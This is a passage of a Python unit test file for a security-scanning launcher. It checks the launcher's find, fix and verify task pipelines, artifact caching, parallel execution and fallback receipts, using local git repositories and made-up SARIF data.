        "tasks/find/output/report.sarif",
        json.dumps(sarif_data).encode("utf-8"),
    )
    self.cache.put_bytes(
        "tasks/find/output/runner.log",
        b"Runner scan finished successfully.\n",
    )

    receipt = ExecutionReceipt(
        status="SUCCESS",
        exit_code=EXIT_OK,
        command="find-diff",
        task_id="find",
        started_at="2026-10-30T00:00:00Z",
        completed_at="2026-10-30T00:00:01Z",
    )
    self.cache.put_receipt("find", receipt)

    outcome = self.launcher.find(self.repo_dir, base_ref="main", diff_workers=4)
    self.assertIsInstance(outcome, FindOutcome)
    self.assertEqual(outcome.finding_ids, ("finding-001", "finding-002"))
    self.assertEqual(
        len(outcome.sarif_report.get("runs", [{}])[0].get("results", [])), 2
    )
    self.assertEqual(outcome.receipt.exit_code, 0)
    self.assertTrue(outcome.ok)
    self.assertEqual(outcome.log, "Runner scan finished successfully.\n")

    manifest = self.cache.get_manifest("find")
    self.assertEqual(manifest.command, "find-diff")
    self.assertEqual(manifest.diff_workers, 4)

    self.assertTrue(self.cache.exists("findings/finding-001.sarif"))
    self.assertTrue(self.cache.exists("findings/finding-002.sarif"))

    self.assertTrue(self.cache.exists("shared/scan-meta.json"))
    scan_meta = self.cache.get_scan_meta()
    self.assertEqual(scan_meta.base_ref, "main")
    expected_sha = _resolve_head_sha(self.repo_dir)
    self.assertEqual(scan_meta.head_sha, expected_sha)
    self.assertNotEqual(scan_meta.head_sha, "HEAD")
    self.assertEqual(scan_meta.finding_ids, ("finding-001", "finding-002"))
    self.assertEqual(
        scan_meta.fingerprints,
        {"finding-001": "raw-fp-1", "finding-002": "raw-fp-2"},
    )

  def test_find_worker_failure_raises_launcher_error(self):
    self.launcher.worker_exit_codes["find"] = EXIT_EXECUTION_FAILURE
    with self.assertRaises(LauncherError) as ctx:
      self.launcher.find(self.repo_dir, base_ref="main")
    self.assertIn("find-diff failed with exit code 3", str(ctx.exception))

  def test_find_corrupt_sarif_raises_launcher_error(self):
    self.cache.put_bytes("tasks/find/output/report.sarif", b"NOT_JSON")
    receipt = ExecutionReceipt(
        status="SUCCESS",
        exit_code=EXIT_OK,
        command="find-diff",
        task_id="find",
        started_at="2026-10-30T00:00:00Z",
        completed_at="2026-10-30T00:00:01Z",
    )
    self.cache.put_receipt("find", receipt)

    with self.assertRaises(LauncherError) as ctx:
      self.launcher.find(self.repo_dir, base_ref="main")
    self.assertIn("Failed to parse output SARIF", str(ctx.exception))

  def test_find_worker_failure_preserves_runner_log_in_error(self):
    self.launcher.worker_exit_codes["find"] = EXIT_EXECUTION_FAILURE
    self.cache.put_bytes(
        "tasks/find/output/runner.log",
        b"Scan worker crashed: syntax error in config\n",
    )
    receipt = ExecutionReceipt(
        status="FAILURE",
        exit_code=EXIT_EXECUTION_FAILURE,
        command="find-diff",
        task_id="find",
        started_at="2026-10-30T00:00:00Z",
        completed_at="2026-10-30T00:00:01Z",
    )
    self.cache.put_receipt("find", receipt)
    with self.assertRaises(LauncherError) as ctx:
      self.launcher.find(self.repo_dir, base_ref="main")
    self.assertIn(
        "Scan worker crashed: syntax error in config", str(ctx.exception)
    )

  def test_find_propagates_storage_cache_errors(self):
    receipt = ExecutionReceipt(
        status="SUCCESS",
        exit_code=EXIT_OK,
        command="find-diff",
        task_id="find",
        started_at="2026-10-30T00:00:00Z",
        completed_at="2026-10-30T00:00:01Z",
    )
    self.cache.put_receipt("find", receipt)

    def failing_get_task_output(task_id, key, dest):
      del task_id, key, dest
      raise ArtifactCacheError("GCS network timeout")

    self.cache.get_task_output = failing_get_task_output  # type: ignore[assignment]
    with self.assertRaises(ArtifactCacheError):
      self.launcher.find(self.repo_dir, base_ref="main")


class TestFixGenerator(unittest.TestCase):
  """Tests for REQ-0004: fix generator, dual selection, and concurrency."""

  def setUp(self):
    self.temp_dir = tempfile.TemporaryDirectory()
    self.temp_path = Path(self.temp_dir.name)
    self.cache_dir = self.temp_path / "cache"
    self.cache = LocalArtifactCache(self.cache_dir)
    self.launcher = _TestLauncher(cache=self.cache)

    scan_meta = ScanMetadata(
        base_ref="main",
        head_sha="sha123",
        finding_ids=("finding-001", "finding-002", "finding-003"),
    )
    self.cache.put_scan_meta(scan_meta)

    for fid in ("finding-001", "finding-002", "finding-003"):
      task_id = f"fix-{fid}"
      self.cache.put_bytes(
          f"tasks/{task_id}/output/{fid}.diff",
          (f"--- a/{fid}.py\n+++ b/{fid}.py\n@@ -1 +1 @@\n-old\n+new\n").encode(
              "utf-8"
          ),
      )
      self.cache.put_bytes(
          f"tasks/{task_id}/output/runner.log",
          f"Generated fix for {fid}\n".encode("utf-8"),
      )
      self.cache.put_receipt(
          task_id,
          ExecutionReceipt(
              status="SUCCESS",
              exit_code=EXIT_OK,
              command="fix",
              task_id=task_id,
              started_at="2026-10-30T00:00:00Z",
              completed_at="2026-10-30T00:00:01Z",
          ),
      )

  def tearDown(self):
    self.temp_dir.cleanup()

  def test_fix_mode_a_explicit_ids(self):
    outcomes = list(self.launcher.fix(finding_ids=["finding-002"]))
    self.assertEqual(len(outcomes), 1)
    outcome = outcomes[0]
    self.assertEqual(outcome.finding_id, "finding-002")
    self.assertIn("+new", outcome.diff)
    self.assertEqual(outcome.receipt.exit_code, 0)
    self.assertTrue(outcome.ok)

    manifest = self.cache.get_manifest("fix-finding-002")
    self.assertEqual(manifest.command, "fix")
    self.assertEqual(manifest.finding_key, "findings/finding-002.sarif")

  def test_fix_mode_a_default_all(self):
    outcomes = list(self.launcher.fix())
    self.assertEqual(len(outcomes), 3)
    fids = {o.finding_id for o in outcomes}
    self.assertEqual(fids, {"finding-001", "finding-002", "finding-003"})

  def test_fix_mode_b_shard_slicing(self):
    outcomes = list(self.launcher.fix(shard=(2, 2)))
    self.assertEqual(len(outcomes), 1)
    self.assertEqual(outcomes[0].finding_id, "finding-002")

  def test_fix_mode_b_empty_shard(self):
    outcomes = list(self.launcher.fix(shard=(4, 4)))
    self.assertEqual(len(outcomes), 0)

  def test_fix_conflict_both_finding_ids_and_shard_raises(self):
    with self.assertRaises(ValidationError) as ctx:
      self.launcher.fix(finding_ids=["finding-001"], shard=(1, 2))
    self.assertIn(
        "Cannot specify both finding_ids and shard", str(ctx.exception)
    )

  def test_fix_invalid_finding_id_raises(self):
    with self.assertRaises(ValidationError):
      self.launcher.fix(finding_ids=["../bad_id"])
    with self.assertRaises(ValidationError):
      self.launcher.fix(finding_ids=["bad:id"])

  def test_fix_invalid_shard_raises(self):
    with self.assertRaises(ValidationError):
      self.launcher.fix(shard=(0, 2))
    with self.assertRaises(ValidationError):
      self.launcher.fix(shard=(3, 2))
    with self.assertRaises(ValidationError):
      self.launcher.fix(shard=(True, 2))  # type: ignore[arg-type]
    with self.assertRaises(ValidationError):
      self.launcher.fix(shard=(1, 2, 3))  # type: ignore[arg-type]

  def test_fix_invalid_max_workers_raises(self):
    with self.assertRaises(ValidationError):
      self.launcher.fix(max_workers=0)
    with self.assertRaises(ValidationError):
      self.launcher.fix(max_workers=True)  # type: ignore[arg-type]

  def test_fix_early_break_invokes_stop(self):
    self.assertFalse(self.launcher.stopped)
    for outcome in self.launcher.fix(max_workers=1):
      del outcome
      break
    self.assertTrue(self.launcher.stopped)

  def test_fix_omits_diff_on_failure(self):
    task_id = "fix-finding-001"
    self.cache.put_receipt(
        task_id,
        ExecutionReceipt(
            status="FAILURE",
            exit_code=1,
            command="fix",
            task_id=task_id,
            started_at="2026-10-30T00:00:00Z",
            completed_at="2026-10-30T00:00:01Z",
            error="Repair failed",
        ),
    )
    self.launcher.worker_exit_codes[task_id] = 1
    outcomes = list(self.launcher.fix(finding_ids=["finding-001"]))
    self.assertEqual(len(outcomes), 1)
    self.assertEqual(outcomes[0].diff, "")
    self.assertFalse(outcomes[0].ok)

  def test_fix_rejects_oversized_diff(self):
    task_id = "fix-finding-001"
    oversized = b"a" * (10 * 1024 * 1024 + 1)
    self.cache.put_bytes(f"tasks/{task_id}/output/finding-001.diff", oversized)
    outcomes = list(self.launcher.fix(finding_ids=["finding-001"]))
    self.assertEqual(len(outcomes), 1)
    outcome = outcomes[0]
    self.assertEqual(outcome.diff, "")
    self.assertFalse(outcome.ok)
    self.assertIn("exceeded maximum size", outcome.error)

  def test_fix_rejects_empty_diff_when_receipt_ok(self):
    task_id = "fix-finding-001"
    self.cache.put_bytes(f"tasks/{task_id}/output/finding-001.diff", b"")
    outcomes = list(self.launcher.fix(finding_ids=["finding-001"]))
    self.assertEqual(len(outcomes), 1)
    outcome = outcomes[0]
    self.assertEqual(outcome.diff, "")
    self.assertFalse(outcome.ok)
    self.assertIn("Empty patch produced for finding finding-001", outcome.error)

  def test_fix_synthesizes_receipt_when_missing(self):
    def fake_run_parallel(tasks, max_workers=1, timeout_seconds=None):
      del max_workers, timeout_seconds
      for t in tasks:
        yield ParallelResult(
            key=t.key,
            task_id=t.task_id,
            receipt=None,
            exit_code=1,
            error="Process vanished",
        )

    self.launcher.run_parallel = fake_run_parallel  # type: ignore[assignment]
    outcomes = list(self.launcher.fix(finding_ids=["finding-001"]))
    self.assertEqual(len(outcomes), 1)
    outcome = outcomes[0]
    self.assertIsNotNone(outcome.receipt)
    self.assertEqual(outcome.receipt.status, "FAILURE")
    self.assertFalse(outcome.ok)
    self.assertEqual(outcome.diff, "")

  def test_fix_propagates_storage_cache_errors(self):
    orig_get_bytes = self.cache.get_bytes

    def failing_get_bytes(key):
      if key.endswith(".diff"):
        raise ArtifactCacheError("GCS network failure reading diff")
      return orig_get_bytes(key)

    self.cache.get_bytes = failing_get_bytes  # type: ignore[assignment]
    with self.assertRaises(ArtifactCacheError):
      list(self.launcher.fix(finding_ids=["finding-001"]))


class TestVerifyGenerator(unittest.TestCase):
  """Tests for REQ-0005: verify generator yielding SPEC-VERIFY statuses."""

  def setUp(self):
    self.temp_dir = tempfile.TemporaryDirectory()
    self.temp_path = Path(self.temp_dir.name)
    self.cache_dir = self.temp_path / "cache"
    self.cache = LocalArtifactCache(self.cache_dir)
    self.launcher = _TestLauncher(cache=self.cache)
    self.repo_dir = self.temp_path / "repo"
    self.repo_dir.mkdir()
    subprocess.run(
        ["git", "init", "-b", "main"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "config", "user.email", "test@example.com"],
        cwd=self.repo_dir,
        check=True,
    )
    subprocess.run(
        ["git", "config", "user.name", "Test"],
        cwd=self.repo_dir,
        check=True,
    )
    (self.repo_dir / "app.py").write_text("print('hi')\n")
    subprocess.run(["git", "add", "app.py"], cwd=self.repo_dir, check=True)
    subprocess.run(
        ["git", "commit", "-m", "initial"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )

    scan_meta = ScanMetadata(
        base_ref="main",
        head_sha="sha123",
        finding_ids=("finding-001", "finding-002"),
    )
    self.cache.put_scan_meta(scan_meta)

    for fid in ("finding-001", "finding-002"):
      task_id = f"verify-{fid}"
      sarif_doc = {
          "version": "2.1.0",
          "runs": [{
              "tool": {"driver": {"name": "CodeMender"}},
              "results": [{
                  "ruleId": "RULE001",
                  "properties": {"status": "DISMISSED"},
              }],
          }],
      }
      self.cache.put_bytes(
          f"tasks/{task_id}/output/{fid}.sarif",
          json.dumps(sarif_doc).encode("utf-8"),
      )
      self.cache.put_bytes(
          f"tasks/{task_id}/output/runner.log",
          f"Verified {fid}\n".encode("utf-8"),
      )
      self.cache.put_receipt(
          task_id,
          ExecutionReceipt(
              status="SUCCESS",
              exit_code=EXIT_OK,
              command="verify",
              task_id=task_id,
              started_at="2026-10-30T00:00:00Z",
              completed_at="2026-10-30T00:00:01Z",
          ),
      )

  def tearDown(self):
    self.temp_dir.cleanup()

  def test_verify_mode_a_explicit_ids(self):
    self.assertFalse(self.cache.exists("shared/repo.bundle"))
    outcomes = list(
        self.launcher.verify(self.repo_dir, finding_ids=["finding-001"])
    )
    self.assertEqual(len(outcomes), 1)
    outcome = outcomes[0]
    self.assertEqual(outcome.finding_id, "finding-001")
    self.assertEqual(outcome.status, "DISMISSED")
    self.assertEqual(outcome.receipt.exit_code, 0)
    self.assertTrue(outcome.ok)
    self.assertTrue(self.cache.exists("shared/repo.bundle"))

    manifest = self.cache.get_manifest("verify-finding-001")
    self.assertEqual(manifest.command, "verify")
    self.assertEqual(manifest.finding_key, "findings/finding-001.sarif")

  def test_verify_stages_repo_snapshot_before_worker_dispatch(self):
    bundle_seen_in_worker: list[bool] = []

    class SnapshotCheckingLauncher(_TestLauncher):
      def _dispatch_worker(self, task_id, timeout_seconds=None):
        assert self.cache is not None
        bundle_seen_in_worker.append(self.cache.exists("shared/repo.bundle"))
        return super()._dispatch_worker(
            task_id, timeout_seconds=timeout_seconds
        )

    launcher = SnapshotCheckingLauncher(cache=self.cache)
    outcomes = list(
        launcher.verify(self.repo_dir, finding_ids=["finding-001"])
    )
    self.assertEqual(len(outcomes), 1)
    self.assertEqual(bundle_seen_in_worker, [True])
    self.assertEqual(
        self.cache.get_bytes("shared/commit.sha").decode("utf-8"),
        _resolve_head_sha(self.repo_dir),
    )

  def test_verify_reuses_warm_scan_snapshot_on_shallow_checkout(self):
    subprocess.run(
        ["git", "checkout", "-b", "feature"], cwd=self.repo_dir, check=True
    )
    (self.repo_dir / "feature.py").write_text("x = 1\n")
    subprocess.run(["git", "add", "feature.py"], cwd=self.repo_dir, check=True)
    subprocess.run(
        ["git", "commit", "-m", "feature"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )

    self.launcher.ensure_repo_snapshot(self.repo_dir, base_ref="main")
    orig_meta = json.loads(
        self.cache.get_bytes("shared/snapshot.meta").decode("utf-8")
    )

    shallow_dir = self.temp_path / "shallow_verify"
    subprocess.run(
        [
            "git",
            "clone",
            "--depth",
            "1",
            f"file://{self.repo_dir}",
            str(shallow_dir),
        ],
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "checkout", "--detach", "HEAD"],
        cwd=shallow_dir,
        check=True,
        capture_output=True,
    )

    with mock.patch(
        "launcher.base.create_repo_bundle",
        side_effect=AssertionError("expected warm snapshot cache hit"),
    ):
      outcomes = list(
          self.launcher.verify(shallow_dir, finding_ids=["finding-001"])
      )

    self.assertEqual(len(outcomes), 1)
    self.assertTrue(outcomes[0].ok)
    self.assertEqual(
        json.loads(
            self.cache.get_bytes("shared/snapshot.meta").decode("utf-8")
        ),
        orig_meta,
    )

  def test_verify_rejects_empty_or_non_git_repo_dir_without_dispatching(self):
    non_git = self.temp_path / "not_a_repo"
    non_git.mkdir()
    for bad_dir in ("", "   ", non_git):
      with self.subTest(bad_dir=bad_dir):
        with self.assertRaises(ValidationError):
          self.launcher.verify(bad_dir, finding_ids=["finding-001"])
    self.assertEqual(self.launcher.worker_calls, [])
    self.assertFalse(self.cache.exists("shared/repo.bundle"))

  def test_verify_empty_shard_skips_repo_snapshot(self):
    outcomes = list(self.launcher.verify(self.repo_dir, shard=(3, 4)))
    self.assertEqual(outcomes, [])
    self.assertEqual(self.launcher.worker_calls, [])
    self.assertFalse(self.cache.exists("shared/repo.bundle"))

  def test_verify_statuses_evaluation(self):
    receipt = ExecutionReceipt(
        status="SUCCESS",
        exit_code=0,
        command="verify",
        task_id="t1",
        started_at="2026-10-30T00:00:00Z",
        completed_at="2026-10-30T00:00:01Z",
    )
    o_verified = VerifyOutcome(
        finding_id="f1", status="VERIFIED", verified_sarif={}, receipt=receipt
    )
    self.assertTrue(o_verified.ok)

    o_open = VerifyOutcome(
        finding_id="f1", status="OPEN", verified_sarif={}, receipt=receipt
    )
    self.assertTrue(o_open.ok)

    o_error = VerifyOutcome(
        finding_id="f1",
        status="ERROR",
        verified_sarif={},
        receipt=receipt,
        error="Failed",
    )
    self.assertFalse(o_error.ok)

  def test_verify_conflict_both_finding_ids_and_shard_raises(self):
    with self.assertRaises(ValidationError) as ctx:
      self.launcher.verify(
          self.repo_dir, finding_ids=["finding-001"], shard=(1, 2)
      )
    self.assertIn(
        "Cannot specify both finding_ids and shard", str(ctx.exception)
    )

  def test_verify_invalid_max_workers_raises(self):
    with self.assertRaises(ValidationError):
      self.launcher.verify(self.repo_dir, max_workers=0)

  def test_verify_early_break_invokes_stop(self):
    self.assertFalse(self.launcher.stopped)
    for outcome in self.launcher.verify(self.repo_dir, max_workers=1):
      del outcome
      break
    self.assertTrue(self.launcher.stopped)

  def test_verify_handles_null_and_malformed_sarif_gracefully(self):
    task_id = "verify-finding-001"
    # Case 1: unparseable JSON
    self.cache.put_bytes(
        f"tasks/{task_id}/output/finding-001.sarif", b"{bad json"
    )
    outcomes = list(
        self.launcher.verify(self.repo_dir, finding_ids=["finding-001"])
    )
    self.assertEqual(len(outcomes), 1)
    self.assertEqual(outcomes[0].status, "ERROR")
    self.assertFalse(outcomes[0].ok)
    self.assertTrue(bool(outcomes[0].error))

    # Case 2: null properties
    null_props_doc = {
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {"name": "cm"}},
            "results": [{"ruleId": "R1", "properties": None}],
        }],
    }
    self.cache.put_bytes(
        f"tasks/{task_id}/output/finding-001.sarif",
        json.dumps(null_props_doc).encode("utf-8"),
    )
    outcomes = list(
        self.launcher.verify(self.repo_dir, finding_ids=["finding-001"])
    )
    self.assertEqual(len(outcomes), 1)
    self.assertEqual(outcomes[0].status, "ERROR")
    self.assertFalse(outcomes[0].ok)
    self.assertTrue(bool(outcomes[0].error))

    # Case 3: status not in recognized set
    invalid_status_doc = {
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {"name": "cm"}},
            "results": [{"ruleId": "R1", "properties": {"status": "UNKNOWN"}}],
        }],
    }
    self.cache.put_bytes(
        f"tasks/{task_id}/output/finding-001.sarif",
        json.dumps(invalid_status_doc).encode("utf-8"),
    )
    outcomes = list(
        self.launcher.verify(self.repo_dir, finding_ids=["finding-001"])
    )
    self.assertEqual(len(outcomes), 1)
    self.assertEqual(outcomes[0].status, "ERROR")
    self.assertFalse(outcomes[0].ok)
    self.assertTrue(bool(outcomes[0].error))

  def test_verify_synthesizes_receipt_when_missing(self):
    def fake_run_parallel(tasks, max_workers=1, timeout_seconds=None):
      del max_workers, timeout_seconds
      for t in tasks:
        yield ParallelResult(
            key=t.key,
            task_id=t.task_id,
            receipt=None,
            exit_code=1,
            error="Lost worker",
        )

    self.launcher.run_parallel = fake_run_parallel  # type: ignore[assignment]
    outcomes = list(
        self.launcher.verify(self.repo_dir, finding_ids=["finding-001"])
    )
    self.assertEqual(len(outcomes), 1)
    outcome = outcomes[0]
    self.assertIsNotNone(outcome.receipt)
    self.assertEqual(outcome.receipt.status, "FAILURE")
    self.assertEqual(outcome.status, "ERROR")
    self.assertFalse(outcome.ok)

  def test_verify_propagates_storage_cache_errors(self):
    orig_get_bytes = self.cache.get_bytes

    def failing_get_bytes(key):
      if key.endswith(".sarif"):
        raise ArtifactCacheError("GCS network failure reading sarif")
      return orig_get_bytes(key)

    self.cache.get_bytes = failing_get_bytes  # type: ignore[assignment]
    with self.assertRaises(ArtifactCacheError):
      list(self.launcher.verify(self.repo_dir, finding_ids=["finding-001"]))

  def test_verify_extracts_dismiss_reason_and_normalizes_false_positive(self):
    task_id = "verify-finding-001"
    sarif_doc = {
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {"name": "CodeMender"}},
            "results": [{
                "ruleId": "RULE001",
                "properties": {
                    "status": "FALSE_POSITIVE",
                    "dismiss_reason": "Known test fixture false positive",
                },
            }],
        }],
    }
    self.cache.put_bytes(
        f"tasks/{task_id}/output/finding-001.sarif",
        json.dumps(sarif_doc).encode("utf-8"),
    )
    outcomes = list(
        self.launcher.verify(self.repo_dir, finding_ids=["finding-001"])
    )
    self.assertEqual(len(outcomes), 1)
    outcome = outcomes[0]
    self.assertEqual(outcome.status, "DISMISSED")
    self.assertEqual(
        outcome.dismiss_reason, "Known test fixture false positive"
    )
    self.assertTrue(outcome.ok)

  def test_verify_resolves_sarif_artifact_path_from_receipt_artifacts(self):
    task_id = "verify-finding-001"
    custom_key = "tasks/verify-finding-001/custom/verified.sarif"
    sarif_doc = {
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {"name": "CodeMender"}},
            "results": [{
                "ruleId": "RULE001",
                "properties": {
                    "status": "VERIFIED",
                    "dismiss_reason": "",
                },
            }],
        }],
    }
    self.cache.put_bytes(custom_key, json.dumps(sarif_doc).encode("utf-8"))
    self.cache.put_receipt(
        task_id,
        ExecutionReceipt(
            status="SUCCESS",
            exit_code=EXIT_OK,
            command="verify",
            task_id=task_id,
            started_at="2026-10-30T00:00:00Z",
            completed_at="2026-10-30T00:00:01Z",
            artifacts={"sarif": custom_key},
        ),
    )
    try:
      self.cache.delete(f"tasks/{task_id}/output/finding-001.sarif")
    except Exception:
      pass

    outcomes = list(
        self.launcher.verify(self.repo_dir, finding_ids=["finding-001"])
    )
    self.assertEqual(len(outcomes), 1)
    outcome = outcomes[0]
    self.assertEqual(outcome.status, "VERIFIED")
    self.assertTrue(outcome.ok)

  def test_verify_does_not_read_sarif_when_receipt_fails(self):
    task_id = "verify-finding-001"
    sarif_doc = {
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {"name": "CodeMender"}},
            "results": [{
                "ruleId": "RULE001",
                "properties": {"status": "VERIFIED"},
            }],
        }],
    }
    self.cache.put_bytes(
        f"tasks/{task_id}/output/finding-001.sarif",
        json.dumps(sarif_doc).encode("utf-8"),
    )
    self.cache.put_receipt(
        task_id,
        ExecutionReceipt(
            status="FAILURE",
            exit_code=1,
            command="verify",
            task_id=task_id,
            started_at="2026-10-30T00:00:00Z",
            completed_at="2026-10-30T00:00:01Z",
            error="Worker crashed before completing verification",
        ),
    )
    self.launcher.worker_exit_codes[task_id] = 1

    outcomes = list(
        self.launcher.verify(self.repo_dir, finding_ids=["finding-001"])
    )
    self.assertEqual(len(outcomes), 1)
    outcome = outcomes[0]
    self.assertEqual(outcome.status, "ERROR")
    self.assertFalse(outcome.ok)
    self.assertEqual(outcome.verified_sarif, {})
    self.assertEqual(outcome.dismiss_reason, "")


class TestRunParallel(unittest.TestCase):
  """Tests for REQ-0006: run_parallel bounded concurrency engine."""

  def test_run_parallel_invalid_max_workers(self):
    launcher = _TestLauncher()
    with self.assertRaises(ValidationError):
      list(launcher.run_parallel([], max_workers=0))

  def test_run_parallel_empty_tasks(self):
    launcher = _TestLauncher()
    results = list(launcher.run_parallel([]))
    self.assertEqual(results, [])

  def test_run_parallel_reraises_not_implemented_error(self):
    launcher = _TestLauncher()

    def _failing_run_isolated(task, *args, **kwargs):
      del task, args, kwargs
      raise NotImplementedError("Feature not implemented")

    launcher.run_isolated = _failing_run_isolated  # type: ignore[assignment]
    tasks = [ParallelTask(key="task1", command="fix")]
    with self.assertRaises(NotImplementedError):
      list(launcher.run_parallel(tasks, max_workers=1))

  def test_run_parallel_executes_and_yields(self):
    launcher = _TestLauncher()

    def _fake_run_isolated(
        task, src_workspace="", temp_root=None, timeout_seconds=None
    ):
      del src_workspace, temp_root, timeout_seconds
      return ParallelResult(key=task.key, exit_code=0, output=b"ok")

    launcher.run_isolated = _fake_run_isolated  # type: ignore[assignment]
    tasks = [
        ParallelTask(key="task1", command="fix"),
        ParallelTask(key="task2", command="fix"),
    ]
    results = list(launcher.run_parallel(tasks, max_workers=2))
    self.assertEqual(len(results), 2)
    keys = {r.key for r in results}
    self.assertEqual(keys, {"task1", "task2"})

  def test_run_parallel_early_break_invokes_stop(self):
    launcher = _TestLauncher()

    def _fake_run_isolated(
        task, src_workspace="", temp_root=None, timeout_seconds=None
    ):
      del src_workspace, temp_root, timeout_seconds
      return ParallelResult(key=task.key, exit_code=0, output=b"ok")

    launcher.run_isolated = _fake_run_isolated  # type: ignore[assignment]
    tasks = [
        ParallelTask(key="task1", command="fix"),
        ParallelTask(key="task2", command="fix"),
    ]
    self.assertFalse(launcher.stopped)
    for res in launcher.run_parallel(tasks, max_workers=1):
      del res
      break
    self.assertTrue(launcher.stopped)

  def test_run_parallel_stages_task_manifest_in_cache(self):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = _TestLauncher(cache=cache)
      task_id = "test-parallel-manifest"
      manifest = RunManifest(
          command="fix",
          task_id=task_id,
          finding_key="findings/finding-001.sarif",
      )
      task = ParallelTask(task_id=task_id, manifest=manifest, key=task_id)
      results = list(launcher.run_parallel([task], max_workers=1))
      self.assertEqual(len(results), 1)
      self.assertTrue(cache.exists(f"tasks/{task_id}/input/manifest.json"))
      cached_manifest = cache.get_manifest(task_id)
      self.assertEqual(cached_manifest.command, "fix")
    finally:
      temp_dir.cleanup()

  def test_run_parallel_cancels_queued_futures_before_stop(self):
    temp_dir = tempfile.TemporaryDirectory()
    try:
      cache = LocalArtifactCache(Path(temp_dir.name))
      launcher = _TestLauncher(cache=cache)

      events: list[Any] = []
      orig_shutdown = concurrent.futures.ThreadPoolExecutor.shutdown
      orig_stop = launcher.stop

      def spied_shutdown(pool_self, wait=True, *, cancel_futures=False):
        events.append(("shutdown", wait, cancel_futures))
        return orig_shutdown(
            pool_self, wait=wait, cancel_futures=cancel_futures
        )

      def spied_stop():
        events.append(("stop",))
        orig_stop()

      launcher.stop = spied_stop  # type: ignore[assignment]

      tasks = [
          ParallelTask(
              task_id=f"task-{i}",
              manifest=RunManifest(
                  command="fix",
                  task_id=f"task-{i}",
                  finding_key=f"findings/f{i}.sarif",
              ),
          )
          for i in range(1, 6)
      ]

      with mock.patch.object(
          concurrent.futures.ThreadPoolExecutor, "shutdown", spied_shutdown
      ):
        for res in launcher.run_parallel(tasks, max_workers=1):
          del res
          break

      self.assertTrue(launcher.stopped)
      self.assertEqual(
          events,
          [
              ("shutdown", False, True),
              ("stop",),
              ("shutdown", True, False),
          ],
      )
    finally:
      temp_dir.cleanup()


class TestFallbackReceiptSynthesis(unittest.TestCase):
  """Tests for REQ-0007: Fallback ExecutionReceipt synthesis on crashes."""

  def test_synthesize_failure_receipt_default(self):
    receipt = _synthesize_fallback_receipt(
        task_id="find",
        exit_code=0,
        error_message="",
        timestamp_start="2026-10-30T00:00:00Z",
    )
    self.assertEqual(receipt.status, "FAILURE")
    self.assertEqual(receipt.exit_code, 1)
    self.assertEqual(receipt.command, "find-diff")
    self.assertEqual(receipt.task_id, "find")
    self.assertIsNotNone(receipt.error)
    self.assertTrue(receipt.to_json())

  def test_synthesize_failure_receipt_oom(self):
    receipt = _synthesize_fallback_receipt(
        task_id="fix-finding-001",
        exit_code=137,
        error_message="Container killed by OOM killer (exit 137).",
        timestamp_start="2026-10-30T00:00:00Z",
        duration_seconds=12.345,
    )
    self.assertEqual(receipt.status, "FAILURE")
    self.assertEqual(receipt.exit_code, 137)
    self.assertEqual(receipt.command, "fix")
    self.assertEqual(receipt.task_id, "fix-finding-001")
    self.assertEqual(receipt.duration_seconds, 12.345)
    self.assertIn("OOM", receipt.error or "")

  def test_synthesize_command_inference(self):
    r_find = _synthesize_fallback_receipt("find", 1, "", "2026-10-30T00:00:00Z")
    self.assertEqual(r_find.command, "find-diff")

    r_fix = _synthesize_fallback_receipt(
        "fix-001", 1, "", "2026-10-30T00:00:00Z"
    )
    self.assertEqual(r_fix.command, "fix")

    r_verify = _synthesize_fallback_receipt(
        "verify-001", 1, "", "2026-10-30T00:00:00Z"
    )
    self.assertEqual(r_verify.command, "verify")

    r_unknown = _synthesize_fallback_receipt(
        "custom-task", 1, "", "2026-10-30T00:00:00Z"
    )
    self.assertEqual(r_unknown.command, "unknown")


class TestLauncherConfigWiring(unittest.TestCase):
  """Tests for BUG-07: LauncherConfig custom timeouts and max_parallel wiring."""

  def setUp(self):
    self.temp_dir = tempfile.TemporaryDirectory()
    self.cache = LocalArtifactCache(Path(self.temp_dir.name))
    self.repo_dir = Path(self.temp_dir.name) / "repo"
    self.repo_dir.mkdir()
    subprocess.run(
        ["git", "init", "-b", "main"],
        cwd=self.repo_dir,
        check=True,
        capture_output=True,
    )
    subprocess.run(
        ["git", "config", "user.email", "test@example.com"],
        cwd=self.repo_dir,
        check=True,
    )
    subprocess.run(
        ["git", "config", "user.name", "Test"], cwd=self.repo_dir, check=True
    )
    (self.repo_dir / "init.txt").write_text("hello\n")
    subprocess.run(["git", "add", "init.txt"], cwd=self.repo_dir, check=True)
    subprocess.run(
        ["git", "commit", "-m", "init"], cwd=self.repo_dir, check=True
    )

  def tearDown(self):
    self.temp_dir.cleanup()

  def test_find_defaults_timeout_seconds_from_launcher_config(self):
    config = LauncherConfig(find_timeout_seconds=4242)
    launcher = _TestLauncher(cache=self.cache, config=config)

    observed_timeouts = []
    orig_run_worker = launcher.run_worker

    def spied_run_worker(task_id, timeout_seconds=None):
      observed_timeouts.append(timeout_seconds)
      return orig_run_worker(task_id, timeout_seconds=timeout_seconds)

    launcher.run_worker = spied_run_worker  # type: ignore[assignment]

    sarif_doc = {
        "version": "2.1.0",
        "runs": [{
            "tool": {"driver": {"name": "CodeMender"}},
            "results": [],
        }],
    }
    self.cache.put_bytes(
        "tasks/find/output/report.sarif", json.dumps(sarif_doc).encode("utf-8")
    )
    self.cache.put_receipt(
        "find",
        ExecutionReceipt(
            status="SUCCESS",
            exit_code=0,
            command="find-diff",
            task_id="find",
            started_at="2026-10-30T00:00:00Z",
            completed_at="2026-10-30T00:00:01Z",
        ),
    )

    launcher.find(self.repo_dir, base_ref="main")
    self.assertEqual(observed_timeouts, [4242])

  def test_fix_defaults_max_workers_and_timeout_from_launcher_config(self):
    config = LauncherConfig(max_parallel=6, fix_timeout_seconds=3333)
    launcher = _TestLauncher(cache=self.cache, config=config)

    observed_calls = []
    orig_run_parallel = launcher.run_parallel

    def spied_run_parallel(
        tasks, max_workers=None, timeout_seconds=None, **kwargs
    ):
      observed_calls.append(
